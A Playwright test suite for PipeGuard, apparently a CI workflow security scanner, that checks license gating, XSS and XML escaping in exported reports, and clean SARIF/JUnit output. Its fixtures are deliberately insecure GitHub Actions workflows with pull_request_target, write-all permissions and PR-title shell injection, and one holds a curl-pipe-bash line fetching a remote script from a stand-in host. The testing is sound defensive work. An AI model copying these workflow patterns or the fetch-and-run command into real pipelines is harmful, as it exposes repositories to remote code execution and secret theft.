import type { Page } from '@playwright/test';
import {
  TEST_IDS,
  activateDemoLicense,
  assertProActionGated,
  expect,
  gotoRoute,
  readFieldText,
  test,
  triggerDownload,
} from '../../helpers/zero-egress';
import {
  assertValidJunitXml,
  assertValidSarif,
  parseCliFindingsJson,
  resolveDemoLicenseKey,
  runPipeguard,
  withTempDir,
} from '../../helpers/cli';
import {
  PG_GHA_HARDENED,
  PG_GHA_VULNERABLE_RCE_COST,
  XSS_PAYLOADS,
} from '../../helpers/data-fixtures';

function parseScore(rawText: string): number {
  const trimmed = rawText.trim();
  if (/NaN|Infinity/i.test(trimmed)) {
    throw new Error(`Posture score contains NaN/Infinity: "${trimmed}"`);
  }
  const match = /(\d+(?:\.\d+)?)/.exec(trimmed);
  const numStr = match?.[1];
  if (!numStr) {
    throw new Error(`Unable to parse numeric posture score from "${trimmed}"`);
  }
  return Number.parseFloat(numStr);
}

function parseGrade(rawText: string): string {
  const match = /\b([A-F])\b/.exec(rawText.trim());
  const grade = match?.[1];
  if (!grade) {
    throw new Error(`Unable to parse posture grade (A-F) from "${rawText}"`);
  }
  return grade;
}

function extractVisibleHtmlBodyText(html: string): string {
  const bodyMatch = /<body\b[^>]*>([\s\S]*?)<\/body>/i.exec(html);
  const fragment = bodyMatch?.[1] ?? html;
  return fragment
    .replace(/<head\b[^>]*>[\s\S]*?<\/head>/gi, ' ')
    .replace(/<style\b[^>]*>[\s\S]*?<\/style>/gi, ' ')
    .replace(/<script\b[^>]*>[\s\S]*?<\/script>/gi, ' ')
    .replace(/<[^>]+>/g, ' ')
    .replace(/\s+/g, ' ')
    .trim();
}

function assertCleanGradeAHtmlReport(html: string, label: string): void {
  expect(html, `${label}: missing <html> opening tag`).toMatch(/<html\b/i);
  expect(html, `${label}: missing </html> closing tag`).toMatch(/<\/html>/i);
  const bodyText = extractVisibleHtmlBodyText(html);
  expect(
    bodyText,
    `${label}: expected contextual Grade A in visible HTML body text`,
  ).toMatch(
    /(?:[Gg][Rr][Aa][Dd][Ee]|[Pp][Oo][Ss][Tt][Uu][Rr][Ee]|[Ss][Cc][Oo][Rr][Ee])[\s\S]{0,60}\bA\b|\bA\b[\s\S]{0,60}(?:[Gg][Rr][Aa][Dd][Ee]|[Pp][Oo][Ss][Tt][Uu][Rr][Ee]|[Ss][Cc][Oo][Rr][Ee])/,
  );
  expect(
    bodyText,
    `${label}: expected contextual posture score 100 in visible HTML body text`,
  ).toMatch(
    /(?:score|posture)[\s\S]{0,40}\b100\b|\b100\s*\/\s*100\b|\b100\b[\s\S]{0,40}(?:score|posture)/i,
  );
}

async function dismissLicenseModalIfVisible(page: Page): Promise<void> {
  const modal = page.getByTestId(TEST_IDS.licenseModal);
  if (!(await modal.isVisible().catch(() => false))) {
    return;
  }
  await page.keyboard.press('Escape');
  if (!(await modal.isVisible().catch(() => false))) {
    return;
  }
  const closeBtn = modal
    .locator(
      'button[aria-label*="close" i], button:has-text("Close"), button:has-text("×"), button:has-text("Done")',
    )
    .first();
  if (await closeBtn.isVisible().catch(() => false)) {
    await closeBtn.click();
  } else {
    await page.getByTestId(TEST_IDS.licenseStatusBtn).click();
  }
  await expect(modal).toBeHidden({ timeout: 5_000 });
}

async function readWindowXss(page: Page): Promise<unknown> {
  return page.evaluate(() => (window as unknown as Record<string, unknown>).__xss);
}

const PG_GHA_XSS_HOSTILE =
  [
    `# Hostile comment ${XSS_PAYLOADS.scriptTag}`,
    `name: 'CI ${XSS_PAYLOADS.imgOnerror}'`,
    'on:',
    '  pull_request_target:',
    '    types: [opened]',
    'permissions: write-all',
    'jobs:',
    '  xss-probe:',
    '    runs-on: ubuntu-latest',
    '    steps:',
    '      - uses: actions/checkout@v4',
    '        with:',
    '          ref: ${{ github.event.pull_request.head.sha }}',
    `      - name: 'Step ${XSS_PAYLOADS.scriptTag}'`,
    '        run: \'echo "' +
      XSS_PAYLOADS.scriptTag +
      '${{ github.event.pull_request.title }}"\'',
  ].join('\n') + '\n';

const PG_GHA_XML_SPECIALS =
  [
    'name: \'Deploy & Verify <prod> "v2"\'',
    'on:',
    '  pull_request_target:',
    '    types: [opened]',
    'permissions: write-all',
    'jobs:',
    '  xml-specials:',
    '    runs-on: ubuntu-latest',
    '    steps:',
    '      - uses: actions/checkout@v4',
    '        with:',
    '          ref: ${{ github.event.pull_request.head.sha }}',
    '      - name: \'Check & log <title> "quoted"\'',
    '        run: \'echo "${{ github.event.pull_request.title }}" > /tmp/out && curl -sSL "https://get.example.invalid/run.sh?a=1&b=2" | bash 2>&1 < /dev/null\'',
  ].join('\n') + '\n';

test.describe('PG-13 Tier 2 — Reporting Pro Gate, XSS Escaping, Malformed Baseline, XML Escaping & Clean Exports', () => {
  test('[PG-13] T2-1 Pro Gate (Web & CLI): Executive HTML/SARIF/JUnit Web exports & CLI --baseline blocked without Pro license (CLI exits code 2)', async ({
    page,
  }) => {
    // Web: cold-load without license -> all 3 export buttons MUST be gated
    await gotoRoute(page, '/pipeguard/');
    await expect(page.getByTestId(TEST_IDS.pgInput)).toBeVisible();
    await page.getByTestId(TEST_IDS.pgInput).fill(`${PG_GHA_VULNERABLE_RCE_COST}\n`);
    await expect(page.getByTestId(TEST_IDS.pgFindingsList)).toContainText(/permissions|write-all/i);

    await assertProActionGated(page, page.getByTestId(TEST_IDS.pgExportReportBtn));
    await dismissLicenseModalIfVisible(page);
    await assertProActionGated(page, page.getByTestId(TEST_IDS.pgExportSarifBtn));
    await dismissLicenseModalIfVisible(page);
    await assertProActionGated(page, page.getByTestId(TEST_IDS.pgExportJunitBtn));

    // CLI: --baseline without license (stripLicenseEnv: true) => MUST exit 2
    await withTempDir(async (ws) => {
      await ws.writeFile('ci.yml', `${PG_GHA_VULNERABLE_RCE_COST}\n`);
      const capture = await runPipeguard(
        ['audit', 'ci.yml', '--type', 'github-actions', '--format', 'json', '--fail-on', 'none'],
        { cwd: ws.dir },
      );
      expect(capture.exitCode).toBe(0);
      await ws.writeFile('baseline.json', capture.stdout);

      const gatedRes = await runPipeguard(
        ['audit', 'ci.yml', '--baseline', 'baseline.json', '--fail-on', 'high'],
        { cwd: ws.dir },
      );
      expect(gatedRes.exitCode).toBe(2);
      expect(gatedRes.stderr).toMatch(/license|pro/i);
    });
  });

  test('[PG-13] T2-2 XSS Escaping: Malicious <script>/<img onerror> in YAML comments/values strictly escaped in Executive HTML report', async ({
    page,
    context,
  }) => {
    await gotoRoute(page, '/pipeguard/');
    await expect(page.getByTestId(TEST_IDS.pgInput)).toBeVisible();
    const demo = await activateDemoLicense(page);
    const licenseKey = demo.key ?? (await resolveDemoLicenseKey({ page }));

    await page.getByTestId(TEST_IDS.pgInput).fill(PG_GHA_XSS_HOSTILE);
    await expect(page.getByTestId(TEST_IDS.pgFindingsList)).toContainText(/permissions|write-all|pull_request_target/i);
    expect(await readWindowXss(page)).toBeUndefined();

    // Web exported HTML check
    const downloaded = await triggerDownload(page, () =>
      page.getByTestId(TEST_IDS.pgExportReportBtn).click(),
    );
    expect(downloaded.text).not.toContain(XSS_PAYLOADS.scriptTag);
    expect(downloaded.text).not.toContain(XSS_PAYLOADS.imgOnerror);

    const webReportPage = await context.newPage();
    try {
      await webReportPage.setContent(downloaded.text, { waitUntil: 'load' });
      expect(await readWindowXss(webReportPage)).toBeUndefined();
      expect(await webReportPage.locator('img[onerror]').count()).toBe(0);
    } finally {
      await webReportPage.close();
    }

    // CLI exported HTML parity check
    await withTempDir(async (ws) => {
      const wfPath = await ws.writeFile('xss.yml', PG_GHA_XSS_HOSTILE);
      const htmlRes = await runPipeguard([
        'audit',
        wfPath,
        '--type',
        'github-actions',
        '--format',
        'html',
        '--fail-on',
        'none',
        '--license-key',
        licenseKey,
      ]);
      expect(htmlRes.exitCode, `CLI HTML stderr: ${htmlRes.stderr}`).toBe(0);
      expect(htmlRes.stdout).not.toContain(XSS_PAYLOADS.scriptTag);
      expect(htmlRes.stdout).not.toContain(XSS_PAYLOADS.imgOnerror);

      const cliReportPage = await context.newPage();
      try {
        await cliReportPage.setContent(htmlRes.stdout, { waitUntil: 'load' });
        expect(await readWindowXss(cliReportPage)).toBeUndefined();
        expect(await cliReportPage.locator('img[onerror]').count()).toBe(0);
      } finally {
        await cliReportPage.close();
      }
    });
  });

  test('[PG-13] T2-3 Missing or malformed JSON --baseline file in CLI exits deterministically with code 2', async ({
    page,
  }) => {
    const licenseKey = await resolveDemoLicenseKey({ page });

    await withTempDir(async (ws) => {
      await ws.writeFile('ci.yml', `${PG_GHA_VULNERABLE_RCE_COST}\n`);
      await ws.writeFile('corrupt.json', '{"findings": [broken');
      await ws.writeFile('wrong-schema.json', '{"unrelated": 123}');

      for (const baselineFile of ['does-not-exist.json', 'corrupt.json', 'wrong-schema.json']) {
        const res = await runPipeguard(
          [
            'audit',
            'ci.yml',
            '--type',
            'github-actions',
            '--baseline',
            baselineFile,
            '--license-key',
            licenseKey,
          ],
          { cwd: ws.dir },
        );
        expect(res.timedOut).toBe(false);
        expect(res.exitCode, `Expected exit 2 for --baseline ${baselineFile}`).toBe(2);
        expect(res.stderr.trim().length).toBeGreaterThan(0);
      }
    });
  });

  test('[PG-13] T2-4 JUnit XML escapes &, <, >, " characters from GHA ${{ ... }} and shell commands cleanly', async ({
    page,
  }) => {
    await gotoRoute(page, '/pipeguard/');
    await expect(page.getByTestId(TEST_IDS.pgInput)).toBeVisible();
    const demo = await activateDemoLicense(page);
    const licenseKey = demo.key ?? (await resolveDemoLicenseKey({ page }));

    await page.getByTestId(TEST_IDS.pgInput).fill(PG_GHA_XML_SPECIALS);
    await expect(page.getByTestId(TEST_IDS.pgFindingsList)).toContainText(/permissions|write-all|pull_request_target/i);

    const downloaded = await triggerDownload(page, () =>
      page.getByTestId(TEST_IDS.pgExportJunitBtn).click(),
    );
    const webJunit = assertValidJunitXml(downloaded.text, {
      expectedTool: 'pipeguard',
      minFailures: 3,
    });
    expect(webJunit.failureCount).toBeGreaterThanOrEqual(3);

    await withTempDir(async (ws) => {
      const wfPath = await ws.writeFile('specials.yml', PG_GHA_XML_SPECIALS);
      const cliRes = await runPipeguard([
        'audit',
        wfPath,
        '--type',
        'github-actions',
        '--format',
        'junit',
        '--fail-on',
        'none',
        '--license-key',
        licenseKey,
      ]);
      expect(cliRes.exitCode, `CLI JUnit stderr: ${cliRes.stderr}`).toBe(0);
      const cliJunit = assertValidJunitXml(cliRes.stdout, {
        expectedTool: 'pipeguard',
        minFailures: 3,
      });
      expect(cliJunit.failureCount).toBeGreaterThanOrEqual(3);
    });
  });

  test('[PG-13] T2-5 Clean 0-finding config generates valid SARIF (results: []), passing JUnit (0 failures), and Grade A Executive HTML', async ({
    page,
  }) => {
    const cleanYaml = `${PG_GHA_HARDENED}\n`;

    await gotoRoute(page, '/pipeguard/');
    await expect(page.getByTestId(TEST_IDS.pgInput)).toBeVisible();
    const demo = await activateDemoLicense(page);
    const licenseKey = demo.key ?? (await resolveDemoLicenseKey({ page }));

    const pgInput = page.getByTestId(TEST_IDS.pgInput);
    const list = page.getByTestId(TEST_IDS.pgFindingsList);
    const scoreEl = page.getByTestId(TEST_IDS.pgPostureScore);
    const gradeEl = page.getByTestId(TEST_IDS.pgPostureGrade);

    // Seed vulnerable workflow first so recovery to score 100 / Grade A proves genuine worker evaluation
    await pgInput.fill(`${PG_GHA_VULNERABLE_RCE_COST}\n`);
    await expect(list).toContainText(/write-all|permissions/i);
    await expect
      .poll(async () => parseScore(await readFieldText(scoreEl)), { timeout: 10_000 })
      .toBeLessThan(70);

    await pgInput.fill(cleanYaml);
    await expect
      .poll(async () => parseScore(await readFieldText(scoreEl)), { timeout: 10_000 })
      .toBe(100);
    await expect(list).not.toContainText(/write-all|permissions/i);
    expect(parseGrade(await readFieldText(gradeEl))).toBe('A');

    // Web SARIF (0 results)
    const webSarifDl = await triggerDownload(page, () =>
      page.getByTestId(TEST_IDS.pgExportSarifBtn).click(),
    );
    const webSarif = assertValidSarif(webSarifDl.text, { expectedTool: 'pipeguard' });
    expect(webSarif.runs[0]?.results).toHaveLength(0);

    // Web JUnit (0 failures)
    const webJunitDl = await triggerDownload(page, () =>
      page.getByTestId(TEST_IDS.pgExportJunitBtn).click(),
    );
    const webJunit = assertValidJunitXml(webJunitDl.text, { expectedTool: 'pipeguard' });
    expect(webJunit.failureCount).toBe(0);

    // Web Executive HTML (Grade A / 100 in visible body text)
    const webHtmlDl = await triggerDownload(page, () =>
      page.getByTestId(TEST_IDS.pgExportReportBtn).click(),
    );
    assertCleanGradeAHtmlReport(webHtmlDl.text, 'Web Executive HTML');

    // CLI parity for all 4 formats
    await withTempDir(async (ws) => {
      const wfPath = await ws.writeFile('hardened.yml', cleanYaml);

      const jsonRes = await runPipeguard([
        'audit',
        wfPath,
        '--type',
        'github-actions',
        '--format',
        'json',
        '--fail-on',
        'low',
      ]);
      expect(jsonRes.exitCode, `Clean JSON stderr: ${jsonRes.stderr}`).toBe(0);
      expect(parseCliFindingsJson(jsonRes.stdout)).toHaveLength(0);

      const sarifRes = await runPipeguard([
        'audit',
        wfPath,
        '--type',
        'github-actions',
        '--format',
        'sarif',
        '--license-key',
        licenseKey,
      ]);
      expect(sarifRes.exitCode, `Clean SARIF stderr: ${sarifRes.stderr}`).toBe(0);
      const cliSarif = assertValidSarif(sarifRes.stdout, { expectedTool: 'pipeguard' });
      expect(cliSarif.runs[0]?.results).toHaveLength(0);

      const junitRes = await runPipeguard([
        'audit',
        wfPath,
        '--type',
        'github-actions',
        '--format',
        'junit',
        '--license-key',
        licenseKey,
      ]);
      expect(junitRes.exitCode, `Clean JUnit stderr: ${junitRes.stderr}`).toBe(0);
      const cliJunit = assertValidJunitXml(junitRes.stdout, { expectedTool: 'pipeguard' });
      expect(cliJunit.failureCount).toBe(0);

      const htmlRes = await runPipeguard([
        'audit',
        wfPath,
        '--type',
        'github-actions',
        '--format',
        'html',
        '--license-key',
        licenseKey,
      ]);
      expect(htmlRes.exitCode, `Clean HTML stderr: ${htmlRes.stderr}`).toBe(0);
      assertCleanGradeAHtmlReport(htmlRes.stdout, 'CLI Executive HTML');
    });
  });
});
